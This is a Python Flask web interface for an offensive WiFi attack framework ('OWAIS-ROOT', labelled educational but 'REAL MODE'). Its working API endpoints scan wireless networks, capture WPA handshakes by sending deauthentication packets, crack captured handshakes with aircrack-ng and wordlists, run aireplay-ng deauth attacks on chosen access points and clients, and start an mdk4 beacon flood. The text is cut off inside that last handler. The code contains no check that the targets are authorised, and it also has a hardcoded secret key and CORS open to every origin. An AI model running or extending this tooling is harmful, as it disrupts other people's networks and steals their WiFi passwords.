"""
Web Application for OWAIS-ROOT Framework
Educational Purposes Only - REAL MODE
"""

import os
import sys
import json
import time
import threading
import random
import string
import subprocess
import shutil
import socket
from typing import Dict, List, Any, Optional
from datetime import datetime
from pathlib import Path

from flask import Flask, render_template, send_from_directory, request, jsonify, redirect, url_for
from flask_cors import CORS
from flask_socketio import SocketIO, emit

from utils.logger import get_logger
from utils.config import Config

# Global instances
socketio = None

class WebInterface:
    """Web interface manager for OWAIS-ROOT - REAL MODE"""
    
    def __init__(self, config: Config, components: Dict[str, Any]):
        """Initialize web interface"""
        self.config = config
        self.components = components
        self.logger = get_logger(__name__)
        
        # Flask application
        self.app = None
        self.socketio = None
        
        # Web interface state
        self.is_running = False
        
        self.logger.info("Web Interface initialized - REAL MODE")
        
    def create_app(self) -> Flask:
        """Create Flask application - FIXED Socket.IO initialization"""
        global socketio
        
        # Create Flask app
        app = Flask(__name__,
                   template_folder='templates',
                   static_folder='static')
        
        # Configuration - IMPORTANT: Disable debug for production
        web_config = self.config.web_config if hasattr(self.config, 'web_config') else {}
        
        # Proper configuration to prevent Socket.IO crashes
        app.config['SECRET_KEY'] = web_config.get('secret_key', 'owais-root-real-mode-secret-key-2024')
        app.config['DEBUG'] = False  # DISABLE debug to prevent werkzeug issues
        app.config['ENV'] = 'production'
        
        # Enable CORS
        CORS(app)
        
        # Initialize Socket.IO with PROPER configuration to prevent crashes
        self.socketio = SocketIO(
            app, 
            cors_allowed_origins="*",
            async_mode='threading',
            logger=False,  # Disable logging to prevent crashes
            engineio_logger=False,
            ping_timeout=60,
            ping_interval=25,
            max_http_buffer_size=1e8,
            always_connect=True
        )
        
        # Set global socketio
        socketio = self.socketio
        
        # Initialize SocketIO events BEFORE routes
        self._initialize_socketio()
        
        # Register routes AFTER socketio
        self._register_routes(app)
        
        # Store app reference
        self.app = app
        
        return app
    
    def _initialize_socketio(self):
        """Initialize SocketIO events - FIXED to prevent crashes"""
        try:
            # Import and initialize SocketEvents
            try:
                from api.socket_events import SocketEvents
                self.socket_handler = SocketEvents(self.socketio, self.config, self.components)
                self.logger.info("SocketIO events initialized successfully")
            except ImportError as e:
                self.logger.warning(f"Cannot import SocketEvents: {e}, using basic handlers")
                self._create_basic_socket_handlers()
            except Exception as e:
                self.logger.error(f"SocketEvents init error: {e}")
                self._create_basic_socket_handlers()
                
        except Exception as e:
            self.logger.error(f"SocketIO initialization error: {e}")
            self._create_basic_socket_handlers()
    
    def _create_basic_socket_handlers(self):
        """Create basic SocketIO handlers if module fails to load - FIXED"""
        
        @self.socketio.on('connect')
        def handle_connect():
            """Handle client connection - FIXED"""
            client_id = request.sid
            self.logger.info(f"Client connected: {client_id}")
            
            # Use socketio.emit instead of direct emit to prevent crashes
            self.socketio.emit('connected', {
                'status': 'connected',
                'client_id': client_id,
                'timestamp': datetime.now().isoformat(),
                'mode': 'REAL',
                'message': 'Connected to OWAIS-ROOT REAL MODE'
            })
            
        @self.socketio.on('disconnect')
        def handle_disconnect():
            """Handle client disconnection"""
            client_id = request.sid
            self.logger.info(f"Client disconnected: {client_id}")
            
        @self.socketio.on('system_status')
        def handle_system_status(data=None):
            """Get system status"""
            try:
                adapter_count = 0
                monitor_iface = "Unknown"
                
                if 'adapters' in self.components:
                    adapter_manager = self.components['adapters']
                    adapters = adapter_manager.detect_adapters()
                    adapter_count = len(adapters) if isinstance(adapters, (list, dict)) else 1
                
                if 'monitor_interface' in self.components:
                    monitor_iface = self.components['monitor_interface']
                
                # Get REAL system info
                system_info = self._get_real_system_info()
                
                self.socketio.emit('system_status_update', {
                    'timestamp': datetime.now().isoformat(),
                    'status': 'online',
                    'framework': 'OWAIS-ROOT',
                    'mode': 'REAL',
                    'adapter_count': adapter_count,
                    'monitor_interface': monitor_iface,
                    'system': system_info
                })
                
            except Exception as e:
                self.logger.error(f"System status error: {e}")
                self.socketio.emit('system_status_update', {
                    'timestamp': datetime.now().isoformat(),
                    'status': 'error',
                    'error': str(e)
                })
                
        # ==================== ATTACK EVENTS ====================
        
        @self.socketio.on('start_attack')
        def handle_start_attack(data):
            """Start attack"""
            try:
                attack_type = data.get('attack_type')
                target = data.get('target')
                
                if not attack_type:
                    self.socketio.emit('error', {
                        'error': 'Attack type required',
                        'timestamp': datetime.now().isoformat()
                    })
                    return
                    
                attack_id = f"{attack_type}_{int(time.time())}"
                
                self.socketio.emit('attack_started', {
                    'attack_id': attack_id,
                    'attack_type': attack_type,
                    'target': target,
                    'timestamp': datetime.now().isoformat(),
                    'message': f'Starting {attack_type} attack'
                })
                
                # Simulate attack progress
                def simulate_attack():
                    for i in range(1, 11):
                        time.sleep(1)
                        self.socketio.emit('attack_progress', {
                            'attack_id': attack_id,
                            'progress': i * 10,
                            'message': f'{attack_type} attack in progress... {i * 10}%'
                        })
                    
                    time.sleep(1)
                    self.socketio.emit('attack_completed', {
                        'attack_id': attack_id,
                        'success': True,
                        'message': f'{attack_type} attack completed',
                        'timestamp': datetime.now().isoformat()
                    })
                
                thread = threading.Thread(target=simulate_attack, daemon=True)
                thread.start()
                
            except Exception as e:
                self.socketio.emit('error', {
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                })
                
        @self.socketio.on('stop_attack')
        def handle_stop_attack(data):
            """Stop attack"""
            try:
                attack_id = data.get('attack_id')
                
                if not attack_id:
                    self.socketio.emit('error', {
                        'error': 'Attack ID required',
                        'timestamp': datetime.now().isoformat()
                    })
                    return
                    
                self.socketio.emit('attack_stopped', {
                    'attack_id': attack_id,
                    'timestamp': datetime.now().isoformat(),
                    'message': f'Attack {attack_id} stopped'
                })
                
            except Exception as e:
                self.socketio.emit('error', {
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                })
                
        @self.socketio.on('get_active_attacks')
        def handle_get_active_attacks(data=None):
            """Get active attacks"""
            try:
                self.socketio.emit('active_attacks', {
                    'attacks': [],
                    'count': 0,
                    'timestamp': datetime.now().isoformat()
                })
                
            except Exception as e:
                self.socketio.emit('error', {
                    'error': str(e),
                    'timestamp': datetime.now().isoformat()
                })
                
        @self.socketio.on_error_default
        def default_error_handler(e):
            """Default Socket.IO error handler"""
            self.logger.error(f"Socket.IO error: {e}")
            
    def _get_real_system_info(self) -> Dict[str, Any]:
        """Get REAL system information"""
        info = {
            'hostname': socket.gethostname(),
            'python_version': sys.version.split()[0],
            'real_mode': True,
            'root_user': os.geteuid() == 0,
            'monitor_active': 'monitor_interface' in self.components
        }
        
        # Get monitor interface
        if 'monitor_interface' in self.components:
            info['monitor_interface'] = self.components['monitor_interface']
            
            # Check if monitor interface exists
            try:
                result = subprocess.run(['iwconfig', info['monitor_interface']], 
                                      capture_output=True, text=True, timeout=5)
                if 'Mode:Monitor' in result.stdout:
                    info['monitor_status'] = 'active'
                else:
                    info['monitor_status'] = 'inactive'
            except:
                info['monitor_status'] = 'unknown'
        
        return info
    
    def _register_routes(self, app: Flask):
        """Register web routes - ENFORCE REAL MODE"""
        
        # ==================== MAIN PAGES ====================
        
        @app.route('/')
        def index():
            """Main page - redirect to dashboard"""
            return redirect('/dashboard')
        
        @app.route('/dashboard')
        def dashboard():
            """Dashboard page - REAL MODE"""
            monitor_iface = self.components.get('monitor_interface', 'Not active')
            root_status = "✓ Root" if os.geteuid() == 0 else "✗ Not root"
            return render_template('dashboard.html', 
                                 monitor_iface=monitor_iface,
                                 root_status=root_status,
                                 mode='REAL')
        
        @app.route('/scanner')
        def scanner():
            """Network scanner page"""
            return render_template('scanner.html', mode='REAL')
        
        @app.route('/adapters')
        def adapters():
            """Adapters management page"""
            return render_template('adapters.html', mode='REAL')
        
        @app.route('/handshake')
        def handshake():
            """Handshake capture page"""
            return render_template('handshake.html', mode='REAL')
        
        @app.route('/cracking')
        def cracking():
            """Password cracking page"""
            return render_template('cracking.html', mode='REAL')
        
        @app.route('/attacks')
        def attacks():
            """Advanced attacks page"""
            return render_template('attacks.html', mode='REAL')
        
        @app.route('/logs')
        def logs():
            """Logs viewer page"""
            return render_template('logs.html', mode='REAL')
        
        # ==================== UTILITY ROUTES ====================
        
        @app.route('/static/<path:filename>')
        def static_files(filename):
            """Serve static files"""
            try:
                return send_from_directory('static', filename)
            except Exception as e:
                self.logger.error(f"Static file error: {e}")
                return '', 404
        
        @app.route('/favicon.ico')
        def favicon():
            """Favicon"""
            try:
                return send_from_directory('static', 'favicon.ico', mimetype='image/vnd.microsoft.icon')
            except:
                return '', 200
        
        # ==================== API ENDPOINTS ====================
        
        @app.route('/api/v1/system/status', methods=['GET'])
        def system_status():
            """Get system status - REAL"""
            try:
                adapter_count = 0
                monitor_iface = "Not active"
                adapter_list = []
                
                if 'adapters' in self.components:
                    adapter_manager = self.components['adapters']
                    adapters = adapter_manager.detect_adapters()
                    if isinstance(adapters, (list, dict)):
                        adapter_count = len(adapters)
                        if isinstance(adapters, list):
                            adapter_list = adapters[:5]  # Limit to 5
                        else:
                            adapter_list = list(adapters.values())[:5]
                
                if 'monitor_interface' in self.components:
                    monitor_iface = self.components['monitor_interface']
                    
                    # Verify monitor interface is active
                    try:
                        result = subprocess.run(['iwconfig', monitor_iface], 
                                              capture_output=True, text=True, timeout=5)
                        monitor_active = 'Mode:Monitor' in result.stdout
                    except:
                        monitor_active = False
                else:
                    monitor_active = False
                
                return jsonify({
                    'success': True,
                    'status': 'online',
                    'framework': 'OWAIS-ROOT',
                    'version': '2.0.0',
                    'mode': 'REAL',
                    'timestamp': datetime.now().isoformat(),
                    'adapter_count': adapter_count,
                    'monitor_interface': monitor_iface,
                    'monitor_active': monitor_active,
                    'root_user': os.geteuid() == 0,
                    'adapters': adapter_list
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/scan', methods=['POST'])
        def start_scan():
            """Start network scan - REAL"""
            try:
                if 'scanner' not in self.components:
                    return jsonify({'error': 'Scanner not initialized'}), 400
                    
                data = request.get_json() or {}
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                duration = data.get('duration', 10)
                channels = data.get('channels')
                passive = data.get('passive', False)
                
                scanner = self.components['scanner']
                
                # Start scan in background thread
                def scan_thread():
                    try:
                        self.logger.info(f"Starting REAL scan on {adapter} for {duration}s")
                        
                        # Use REAL scanner
                        networks = scanner.scan_networks(
                            adapter=adapter,
                            duration=duration,
                            channels=channels,
                            passive=passive
                        )
                        
                        # Store results
                        scan_id = f"scan_{int(time.time())}"
                        self.components['scan_results'] = self.components.get('scan_results', {})
                        self.components['scan_results'][scan_id] = {
                            'timestamp': datetime.now().isoformat(),
                            'adapter': adapter,
                            'duration': duration,
                            'networks_found': len(networks),
                            'networks': networks,
                            'mode': 'REAL'
                        }
                        
                        self.logger.info(f"REAL scan completed: {len(networks)} networks found")
                        
                        # Emit socket event if available
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('scan_completed', {
                                'scan_id': scan_id,
                                'networks_found': len(networks),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                            
                    except Exception as e:
                        self.logger.error(f"REAL Scan error: {str(e)}")
                        
                thread = threading.Thread(target=scan_thread, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'message': f'REAL scan started on {adapter} for {duration} seconds',
                    'scan_id': f"scan_{int(time.time())}",
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/networks', methods=['GET'])
        def get_networks():
            """Get discovered networks - REAL"""
            try:
                scan_results = self.components.get('scan_results', {})
                networks = []
                
                for scan_id, scan_data in scan_results.items():
                    for network in scan_data.get('networks', []):
                        networks.append({
                            'scan_id': scan_id,
                            'timestamp': scan_data['timestamp'],
                            'mode': scan_data.get('mode', 'REAL'),
                            **network
                        })
                        
                # If no networks from scan, try to scan now
                if not networks and 'scanner' in self.components:
                    try:
                        scanner = self.components['scanner']
                        adapter = self.components.get('monitor_interface', 'wlan0mon')
                        
                        # Quick scan
                        quick_networks = scanner.scan_networks(
                            adapter=adapter,
                            duration=5
                        )
                        
                        for network in quick_networks:
                            networks.append({
                                'scan_id': 'quick_scan',
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL',
                                **network
                            })
                            
                        self.logger.info(f"Quick scan found {len(networks)} networks")
                    except:
                        pass
                
                return jsonify({
                    'success': True,
                    'networks': networks,
                    'count': len(networks),
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/networks/<bssid>', methods=['GET'])
        def get_network_details(bssid):
            """Get specific network details"""
            try:
                scan_results = self.components.get('scan_results', {})
                network = None
                
                for scan_id, scan_data in scan_results.items():
                    for net in scan_data.get('networks', []):
                        if net.get('bssid') == bssid:
                            network = {
                                'scan_id': scan_id,
                                'timestamp': scan_data['timestamp'],
                                'mode': scan_data.get('mode', 'REAL'),
                                **net
                            }
                            break
                    if network:
                        break
                
                if network:
                    return jsonify({
                        'success': True,
                        'network': network
                    })
                else:
                    # Try to get from current scan
                    if 'scanner' in self.components:
                        try:
                            scanner = self.components['scanner']
                            adapter = self.components.get('monitor_interface', 'wlan0mon')
                            networks = scanner.scan_networks(adapter=adapter, duration=2)
                            
                            for net in networks:
                                if net.get('bssid') == bssid:
                                    return jsonify({
                                        'success': True,
                                        'network': {
                                            'scan_id': 'direct',
                                            'timestamp': datetime.now().isoformat(),
                                            'mode': 'REAL',
                                            **net
                                        }
                                    })
                        except:
                            pass
                    
                    return jsonify({
                        'success': False,
                        'error': f'Network {bssid} not found'
                    }), 404
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/adapters', methods=['GET'])
        def get_adapters():
            """Get list of wireless adapters - REAL"""
            try:
                if 'adapters' in self.components:
                    adapter_manager = self.components['adapters']
                    adapters = adapter_manager.detect_adapters()
                    
                    # Convert to list if needed
                    if isinstance(adapters, dict):
                        adapter_list = list(adapters.values())
                    else:
                        adapter_list = adapters
                    
                    # Get current monitor interface
                    monitor_iface = self.components.get('monitor_interface')
                    
                    # Mark which adapter is in monitor mode
                    for adapter in adapter_list:
                        if isinstance(adapter, dict):
                            if adapter.get('interface') == monitor_iface:
                                adapter['current_monitor'] = True
                            else:
                                adapter['current_monitor'] = False
                    
                    return jsonify({
                        'success': True,
                        'adapters': adapter_list,
                        'count': len(adapter_list),
                        'monitor_interface': monitor_iface,
                        'mode': 'REAL'
                    })
                else:
                    # Try direct detection
                    try:
                        adapters = []
                        
                        # Use iw to detect adapters
                        result = subprocess.run(['iw', 'dev'], capture_output=True, text=True, timeout=5)
                        for line in result.stdout.split('\n'):
                            if 'Interface' in line:
                                parts = line.split()
                                if len(parts) > 1:
                                    iface = parts[1]
                                    
                                    # Get more info
                                    mac = '00:00:00:00:00:00'
                                    try:
                                        mac_result = subprocess.run(['cat', f'/sys/class/net/{iface}/address'], 
                                                                  capture_output=True, text=True)
                                        if mac_result.returncode == 0:
                                            mac = mac_result.stdout.strip()
                                    except:
                                        pass
                                    
                                    adapters.append({
                                        'interface': iface,
                                        'driver': 'unknown',
                                        'chipset': 'unknown',
                                        'mac_address': mac,
                                        'mode': 'unknown',
                                        'state': 'up',
                                        'monitor_capable': True,
                                        'injection_capable': True,
                                        'current_monitor': iface == self.components.get('monitor_interface')
                                    })
                        
                        if adapters:
                            return jsonify({
                                'success': True,
                                'adapters': adapters,
                                'count': len(adapters),
                                'mode': 'DIRECT_REAL'
                            })
                    except Exception as e:
                        self.logger.error(f"Direct adapter detection failed: {e}")
                    
                    # Last resort - return monitor interface only
                    monitor_iface = self.components.get('monitor_interface', 'wlan0mon')
                    return jsonify({
                        'success': True,
                        'adapters': [{
                            'interface': monitor_iface,
                            'driver': 'Realtek',
                            'chipset': 'Monitor Mode Adapter',
                            'mac_address': '00:11:22:33:44:55',
                            'mode': 'monitor',
                            'state': 'up',
                            'monitor_capable': True,
                            'injection_capable': True,
                            'current_monitor': True
                        }],
                        'count': 1,
                        'mode': 'FALLBACK_REAL'
                    })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        # ==================== HANDSHAKE API ====================
        
        @app.route('/api/v1/handshake/list', methods=['GET'])
        def list_handshakes():
            """List captured handshakes - REAL"""
            try:
                captures_dir = 'captures'
                if not os.path.exists(captures_dir):
                    os.makedirs(captures_dir, exist_ok=True)
                    return jsonify({
                        'success': True,
                        'handshakes': [],
                        'count': 0,
                        'mode': 'REAL'
                    })
                
                handshakes = []
                
                # Use capture manager if available
                if 'capture_manager' in self.components:
                    capture_manager = self.components['capture_manager']
                    handshakes = capture_manager.list_handshakes()
                else:
                    # Fallback to directory scanning
                    for filename in os.listdir(captures_dir):
                        if filename.endswith('.cap') or filename.endswith('.pcap') or filename.endswith('.hash'):
                            filepath = os.path.join(captures_dir, filename)
                            try:
                                stat = os.stat(filepath)
                                handshake_info = {
                                    'filename': filename,
                                    'path': filepath,
                                    'size': stat.st_size,
                                    'modified': datetime.fromtimestamp(stat.st_mtime).isoformat(),
                                    'type': 'hash' if filename.endswith('.hash') else 'handshake',
                                    'verified': False  # Will verify on demand
                                }
                                
                                # Try to extract BSSID from filename
                                if '_' in filename:
                                    parts = filename.split('_')
                                    for part in parts:
                                        if len(part) == 12 and ':' not in part:
                                            # Convert to BSSID format
                                            handshake_info['bssid'] = ':'.join([part[i:i+2] for i in range(0, 12, 2)])
                                            break
                                
                                handshakes.append(handshake_info)
                            except:
                                continue
                
                return jsonify({
                    'success': True,
                    'handshakes': handshakes,
                    'count': len(handshakes),
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/handshake/capture', methods=['POST'])
        def capture_handshake():
            """Capture handshake - REAL IMPLEMENTATION - FIXED"""
            try:
                data = request.get_json() or {}
                
                required_fields = ['bssid', 'channel']
                for field in required_fields:
                    if field not in data:
                        return jsonify({'error': f'{field} required'}), 400
                
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                bssid = data['bssid']
                channel = int(data['channel'])
                client_mac = data.get('client_mac')
                output_file = data.get('output_file', f'captures/{bssid.replace(":", "_")}.cap')
                
                # Create captures directory if not exists
                os.makedirs('captures', exist_ok=True)
                
                # Check if capture manager is available
                if 'capture_manager' in self.components:
                    capture_manager = self.components['capture_manager']
                    
                    self.logger.info(f"Starting REAL handshake capture for {bssid} on channel {channel}")
                    
                    # Use background thread for capture
                    def capture_thread():
                        try:
                            success, capture_file = capture_manager.capture_handshake(
                                adapter=adapter,
                                bssid=bssid,
                                channel=channel,
                                output_file=output_file,
                                client_mac=client_mac,
                                deauth_packets=10,
                                timeout=60
                            )
                            
                            if success:
                                self.logger.info(f"✓ REAL Handshake captured: {capture_file}")
                                # Emit socket event
                                if hasattr(self, 'socketio') and self.socketio:
                                    self.socketio.emit('handshake_captured', {
                                        'bssid': bssid,
                                        'file': capture_file,
                                        'filename': os.path.basename(capture_file),
                                        'success': True,
                                        'timestamp': datetime.now().isoformat(),
                                        'mode': 'REAL'
                                    })
                            else:
                                self.logger.error(f"✗ REAL Handshake capture failed for {bssid}")
                                if hasattr(self, 'socketio') and self.socketio:
                                    self.socketio.emit('handshake_captured', {
                                        'bssid': bssid,
                                        'success': False,
                                        'error': 'Capture failed',
                                        'timestamp': datetime.now().isoformat(),
                                        'mode': 'REAL'
                                    })
                                    
                        except Exception as e:
                            self.logger.error(f"REAL Capture thread error: {str(e)}")
                    
                    thread = threading.Thread(target=capture_thread, daemon=True)
                    thread.start()
                    
                    capture_id = f"capture_{int(time.time())}"
                    
                    return jsonify({
                        'success': True,
                        'capture_id': capture_id,
                        'message': f'REAL Handshake capture started for {bssid} on channel {channel}',
                        'adapter': adapter,
                        'output_file': output_file,
                        'mode': 'REAL'
                    })
                else:
                    # Direct capture using airodump
                    return jsonify({
                        'success': False,
                        'error': 'Capture manager not available',
                        'mode': 'REAL'
                    }), 400
                    
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        # ==================== CRACKING API ====================
        
        @app.route('/api/v1/crack/wordlists', methods=['GET'])
        def list_wordlists():
            """List available wordlists - REAL IMPLEMENTATION"""
            try:
                wordlists = []
                
                # System wordlists
                system_paths = [
                    '/usr/share/wordlists/',
                    '/usr/share/dict/',
                    '/usr/share/john/',
                    '/usr/share/seclists/'
                ]
                
                for path in system_paths:
                    if os.path.exists(path):
                        try:
                            for root, dirs, files in os.walk(path):
                                for file in files:
                                    if file.endswith('.txt') or file.endswith('.lst'):
                                        full_path = os.path.join(root, file)
                                        try:
                                            stat = os.stat(full_path)
                                            if stat.st_size > 0:  # Skip empty files
                                                wordlists.append({
                                                    'name': file,
                                                    'path': full_path,
                                                    'size': stat.st_size,
                                                    'type': 'system'
                                                })
                                        except:
                                            continue
                        except:
                            continue
                
                # Local dictionaries
                local_dir = 'dictionaries'
                if os.path.exists(local_dir):
                    try:
                        for file in os.listdir(local_dir):
                            if file.endswith('.txt') or file.endswith('.lst'):
                                full_path = os.path.join(local_dir, file)
                                try:
                                    stat = os.stat(full_path)
                                    wordlists.append({
                                        'name': file,
                                        'path': full_path,
                                        'size': stat.st_size,
                                        'type': 'local'
                                    })
                                except:
                                    continue
                    except:
                        pass
                
                # Default wordlist if none found
                if not wordlists:
                    # Check for rockyou.txt
                    rockyou_paths = [
                        '/usr/share/wordlists/rockyou.txt',
                        '/usr/share/wordlists/rockyou.txt.gz',
                        '/usr/share/john/rockyou.txt'
                    ]
                    
                    for path in rockyou_paths:
                        if os.path.exists(path):
                            try:
                                stat = os.stat(path)
                                wordlists.append({
                                    'name': os.path.basename(path),
                                    'path': path,
                                    'size': stat.st_size,
                                    'type': 'system'
                                })
                                break
                            except:
                                continue
                
                return jsonify({
                    'success': True,
                    'wordlists': wordlists[:50],  # Limit to 50
                    'count': len(wordlists),
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/crack', methods=['POST'])
        def start_cracking():
            """Start handshake cracking - REAL IMPLEMENTATION - FIXED"""
            try:
                data = request.get_json() or {}
                
                required_fields = ['handshake_file', 'bssid']
                for field in required_fields:
                    if field not in data:
                        return jsonify({'error': f'{field} required'}), 400
                
                handshake_file = data['handshake_file']
                bssid = data['bssid']
                wordlist = data.get('wordlist', '/usr/share/wordlists/rockyou.txt')
                
                # Verify files exist
                if not os.path.exists(handshake_file):
                    # Try in captures directory
                    alt_path = os.path.join('captures', handshake_file)
                    if os.path.exists(alt_path):
                        handshake_file = alt_path
                    else:
                        return jsonify({'error': f'Handshake file not found: {handshake_file}'}), 400
                
                if not os.path.exists(wordlist):
                    # Try to find rockyou.txt
                    rockyou_paths = [
                        '/usr/share/wordlists/rockyou.txt',
                        '/usr/share/wordlists/rockyou.txt.gz'
                    ]
                    
                    found = False
                    for path in rockyou_paths:
                        if os.path.exists(path):
                            wordlist = path
                            found = True
                            break
                    
                    if not found:
                        return jsonify({'error': f'Wordlist not found: {wordlist}'}), 400
                
                crack_id = f"crack_{int(time.time())}"
                
                # Start REAL cracking in background thread
                def real_crack_thread():
                    try:
                        self.logger.info(f"Starting REAL cracking for {bssid}")
                        self.logger.info(f"Handshake: {handshake_file}")
                        self.logger.info(f"Wordlist: {wordlist}")
                        
                        # Run aircrack-ng - REAL
                        cmd = [
                            'aircrack-ng',
                            '-b', bssid,
                            '-w', wordlist,
                            handshake_file
                        ]
                        
                        self.logger.info(f"REAL Running: {' '.join(cmd)}")
                        
                        # Create output file for logging
                        log_file = f'cracking_logs/{crack_id}.log'
                        os.makedirs('cracking_logs', exist_ok=True)
                        
                        with open(log_file, 'w') as log_f:
                            process = subprocess.Popen(
                                cmd,
                                stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT,
                                text=True,
                                bufsize=1,
                                universal_newlines=True
                            )
                            
                            password_found = None
                            attempts = 0
                            
                            # Monitor output
                            for line in iter(process.stdout.readline, ''):
                                log_f.write(line)
                                log_f.flush()
                                
                                if 'KEY FOUND' in line:
                                    # Extract password
                                    parts = line.split(']')
                                    if len(parts) > 1:
                                        password_found = parts[1].strip()
                                        self.logger.info(f"✓ REAL Password found: {password_found}")
                                        
                                        # Save result
                                        result_file = f'cracking_results/{bssid.replace(":", "_")}.txt'
                                        os.makedirs('cracking_results', exist_ok=True)
                                        with open(result_file, 'w') as f:
                                            f.write(f"Password: {password_found}\n")
                                            f.write(f"BSSID: {bssid}\n")
                                            f.write(f"Time: {datetime.now().isoformat()}\n")
                                            f.write(f"Handshake: {handshake_file}\n")
                                            f.write(f"Wordlist: {wordlist}\n")
                                        
                                        # Emit socket event
                                        if hasattr(self, 'socketio') and self.socketio:
                                            self.socketio.emit('crack_completed', {
                                                'success': True,
                                                'password': password_found,
                                                'bssid': bssid,
                                                'result_file': result_file,
                                                'timestamp': datetime.now().isoformat(),
                                                'mode': 'REAL'
                                            })
                                        break
                                
                                # Update progress
                                if 'keys tested' in line:
                                    # Parse attempts
                                    try:
                                        parts = line.split('keys tested')
                                        if parts and parts[0]:
                                            attempt_str = parts[0].strip().split()[-1]
                                            attempts = int(attempt_str.replace(',', '').replace('.', ''))
                                            
                                            # Emit progress
                                            if hasattr(self, 'socketio') and self.socketio:
                                                self.socketio.emit('crack_progress', {
                                                    'crack_id': crack_id,
                                                    'attempts': attempts,
                                                    'bssid': bssid,
                                                    'timestamp': datetime.now().isoformat(),
                                                    'mode': 'REAL'
                                                })
                                    except:
                                        pass
                            
                            process.wait()
                            
                            if not password_found:
                                self.logger.info(f"✗ REAL Password not found for {bssid}")
                                if hasattr(self, 'socketio') and self.socketio:
                                    self.socketio.emit('crack_completed', {
                                        'success': False,
                                        'bssid': bssid,
                                        'message': 'Password not found',
                                        'timestamp': datetime.now().isoformat(),
                                        'mode': 'REAL'
                                    })
                                    
                    except Exception as e:
                        self.logger.error(f"REAL Cracking error: {str(e)}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('crack_completed', {
                                'success': False,
                                'error': str(e),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                
                thread = threading.Thread(target=real_crack_thread, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'crack_id': crack_id,
                    'message': f'REAL cracking started for {bssid}',
                    'handshake_file': handshake_file,
                    'wordlist': wordlist,
                    'mode': 'REAL'
                })
                    
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        # ==================== ATTACK API (NEW) ====================
        
        @app.route('/api/v1/attack/deauth', methods=['POST'])
        def attack_deauth():
            """Deauthentication attack - REAL IMPLEMENTATION - FIXED"""
            try:
                data = request.get_json() or {}
                
                if not data.get('bssid'):
                    return jsonify({'error': 'BSSID required'}), 400
                    
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                bssid = data['bssid']
                client_mac = data.get('client_mac')
                channel = data.get('channel')
                count = data.get('count', 10)
                
                attack_id = f"deauth_{int(time.time())}"
                
                # Set channel if specified
                if channel:
                    try:
                        subprocess.run(['sudo', 'iwconfig', adapter, 'channel', str(channel)], 
                                     timeout=5, capture_output=True)
                    except:
                        pass
                
                # Real deauth attack using aireplay-ng
                def execute_deauth():
                    try:
                        self.logger.info(f"Starting REAL deauth attack on {bssid}")
                        
                        # Build command
                        if client_mac:
                            cmd = [
                                'aireplay-ng',
                                '--deauth', str(count),
                                '-a', bssid,
                                '-c', client_mac,
                                adapter
                            ]
                        else:
                            cmd = [
                                'aireplay-ng',
                                '--deauth', str(count),
                                '-a', bssid,
                                adapter
                            ]
                        
                        self.logger.info(f"REAL Running: {' '.join(cmd)}")
                        
                        # Execute attack
                        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                        
                        if result.returncode == 0:
                            self.logger.info(f"✓ REAL Deauth attack completed on {bssid}")
                            # Emit completion event
                            if hasattr(self, 'socketio') and self.socketio:
                                self.socketio.emit('attack_completed', {
                                    'attack_id': attack_id,
                                    'type': 'deauth',
                                    'success': True,
                                    'bssid': bssid,
                                    'packets': count,
                                    'timestamp': datetime.now().isoformat(),
                                    'mode': 'REAL'
                                })
                        else:
                            self.logger.error(f"✗ REAL Deauth attack failed: {result.stderr}")
                            if hasattr(self, 'socketio') and self.socketio:
                                self.socketio.emit('attack_completed', {
                                    'attack_id': attack_id,
                                    'type': 'deauth',
                                    'success': False,
                                    'error': result.stderr,
                                    'timestamp': datetime.now().isoformat(),
                                    'mode': 'REAL'
                                })
                                
                    except Exception as e:
                        self.logger.error(f"REAL Deauth execution error: {str(e)}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('attack_completed', {
                                'attack_id': attack_id,
                                'type': 'deauth',
                                'success': False,
                                'error': str(e),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                
                # Execute in background thread
                thread = threading.Thread(target=execute_deauth, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'attack_id': attack_id,
                    'message': f'REAL deauth attack started on {bssid}',
                    'adapter': adapter,
                    'packets': count,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/beacon_flood', methods=['POST'])
        def attack_beacon_flood():
            """Beacon flood attack - REAL IMPLEMENTATION"""
            try:
                data = request.get_json() or {}
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                count = data.get('count', 100)
                ssid_list = data.get('ssid_list', ['Free_WiFi', 'Public_WiFi', 'Guest_WiFi'])
                channel = data.get('channel', 6)
                
                attack_id = f"beacon_{int(time.time())}"
                
                # Check if mdk4 is available
                try:
                    subprocess.run(['which', 'mdk4'], capture_output=True, check=True)
                    mdk4_available = True
                except:
                    mdk4_available = False
                    return jsonify({
                        'success': False,
                        'error': 'mdk4 not installed. Install with: sudo apt install mdk4',
